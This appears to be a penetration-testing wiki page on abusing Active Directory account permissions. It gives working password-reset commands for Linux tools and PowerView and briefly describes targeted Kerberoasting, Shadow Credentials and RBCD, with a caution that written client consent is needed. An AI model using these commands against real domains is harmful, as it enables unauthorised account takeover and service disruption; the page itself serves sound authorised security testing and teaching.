---
title: Account ACL Abuse
description: Abuse account ACL to take it over
categories: [Active Directory, Privilege Escalation]
tags: [Active Directory, Privilege Escalation, Lateral Movement, ACL Abuse]
weight: 2
---

## Force Change Password
The most naive method is to simply change that user's password. With `ForceChangePassword` access, which is included with `GenericAll` access on a user, we should be able to change that user's password without knowing their current password.

{{% alert title="Note" %}}
Changing an account's password is considered **destructive** to the environment due to the potential disruption it may cause. With the account's password changed, users may not be able to log in. If the account is a service account, the service can become unavailable. During real-life engagements, only use this technique if written consent from the client is obtained.
{{% /alert %}}

### Linux Perspective
From the Linux perspective, we can use the `net` command that is part of the Samba toolkit or `bloodyAD` to achieve this.
```bash
# Password for attacking user will be prompted
net rpc password <target_user> -U <domain>/<username> -S <dc_ip>
```
```bash
bloodyAD --host <dc_ip> -d <domain> -u <username> -p <password> set password svc_sql <new_password>
```
```bash
nxc smb <dc_host> -u <username> -p <password> -M change-password -o USER=<target_user> NEWPASS=<new_password>
```
```bash
changepasswd.py '<domain>/<target_user>@<dc_host>' -no-pass -altuser '<domain>/<username>' -altpass '<password>' -reset -newpass '<new_password>'
```

### Windows Perspective
We may use PowerView's `Set-DomainUserPassword` function to reset the target's password.
```powershell
Import-Module .\PowerView.ps1
$NewPassword = ConvertTo-SecureString <new_password> -AsPlainText -Force
Set-DomainUserPassword -Identity <target_user> -AccountPassword $NewPassword
```

## Targeted Kerberoasting
We can leverage the ability to write the target user's `servicePrincipalName` property (`GenericAll` or `GenericWrite` access required) to create a fake SPN and Kerberoast it like a normal service account and recover the target user's password via offline cracking. However, our ability to recover the plaintext password depends on the user's password strength.

Check out the article on [Kerberoasting]({{< relref "/docs/active_directory/movement/kerberos/kerberoast/#targeted-kerberoasting">}}) for more details.
it
## Shadow Credentials
If the attacker has the appropriate permission to overwrite the `msDS-KeyCredentialLink` attribute of an account, **Shadow Credentials** may be used to obtain a TGT for the target account by leveraging PKINIT. Furthermore, [UnPAC-the-hash]({{< relref "/docs/active_directory/movement/adcs/unpac_the_hash/">}}) may be used to obtain the account's NT hash.

See this dedicated article on [Shadow Credentials]({{< relref "/docs/active_directory/movement/acl_abuse/shadow_cred/">}}) to learn more.

## Resource-Based Constrained Delegation
If we have the appropriate permission to modify the `msDS-AllowedToActOnBehalfOfOtherIdentity` attribute of a domain account, we may be able to leverage **Resource-based constrained delegation (RBCD)** in order to obtain a ticket authenticating to that account.

Usually, the target is a service account or machine account, where we would be able to impersonate a high-privilege user to gain unauthorized, privileged access. However, RBCD abuse on accounts without SPN is possible by leveraging S4U2self and U2U, but the procedure requires changing account password, rendering that account unusable in production environments.

Read this article on [Resource-based constrained delegation]({{< relref "/docs/active_directory/movement/kerberos/delegation/rbcd/">}}) to learn more.
